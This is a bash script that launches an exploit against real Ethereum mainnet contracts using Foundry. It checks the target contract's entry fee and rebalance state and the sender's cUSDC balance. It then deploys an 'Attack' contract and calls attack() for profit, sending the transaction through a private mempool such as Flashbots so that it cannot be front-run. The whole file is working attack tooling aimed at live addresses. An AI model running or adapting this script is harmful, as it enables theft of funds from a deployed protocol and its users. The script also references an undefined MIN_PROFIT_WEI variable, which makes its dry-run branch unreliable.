#!/usr/bin/env bash
# EX-08 guarded private-mempool submitter. Default dry-run; broadcast requires --broadcast and CONFIRM_BROADCAST=YES.
set -euo pipefail
cd "$(dirname "$0")"
MODE="dry-run"
if [ "${1:-}" = "--broadcast" ]; then MODE="broadcast"; fi
if [ "${1:-}" != "" ] && [ "${1:-}" != "--broadcast" ]; then echo "usage: $0 [--broadcast]"; exit 2; fi
: "${RPC_URL:?set RPC_URL (Ethereum chain id 1)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env}"
: "${CUSDC_AMOUNT:?set CUSDC_AMOUNT raw cUSDC units}"
RSET="0xb32c960c46f28059C2B5F1C3eCC2b9DD77aB0aA0"
CUSDC="0x39AA39c021dfbaE8faC545936693aC917d5E7563"
CHAIN_ID=$(cast chain-id --rpc-url "$RPC_URL")
[ "$CHAIN_ID" = "1" ] || { echo "ABORT: chain id $CHAIN_ID != 1"; exit 1; }
SENDER=$(cast wallet address --private-key "$PRIVATE_KEY")
BAL=$(cast call "$CUSDC" "balanceOf(address)(uint256)" "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')
ENTRY=$(cast call "$RSET" "entryFee()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
STATE=$(cast call "$RSET" "rebalanceState()(uint8)" --rpc-url "$RPC_URL" | awk '{print $1}')
[ "$ENTRY" = "0" ] && [ "$STATE" = "0" ] || { echo "ABORT: state/entryFee changed"; exit 1; }
[ "$BAL" -ge "$CUSDC_AMOUNT" ] || { echo "ABORT: sender lacks cUSDC"; exit 1; }
echo "PREFLIGHT sender=$SENDER cUSDC=$BAL required=$CUSDC_AMOUNT entryFee=0 state=0"
PRIVATE_RPC_URL="${PRIVATE_RPC_URL:-REDACTED}"
if [ "$MODE" = "broadcast" ]; then
  [ "${CONFIRM_BROADCAST:-NO}" = "YES" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES"; exit 1; }
  echo "Submitting via $PRIVATE_RPC_URL (Flashbots Protect default; set PRIVATE_RPC_URL to MEV Blocker/bloXroute as desired)"
  forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --rpc-url "$PRIVATE_RPC_URL" --sender "$SENDER" --broadcast -vvvv
else
  echo "DRY-RUN: would deploy Attack, approve cUSDC, call attack($CUSDC_AMOUNT,$MIN_PROFIT_WEI) via ${PRIVATE_RPC_URL}"
  forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --sender "$SENDER" -vvvv
fi
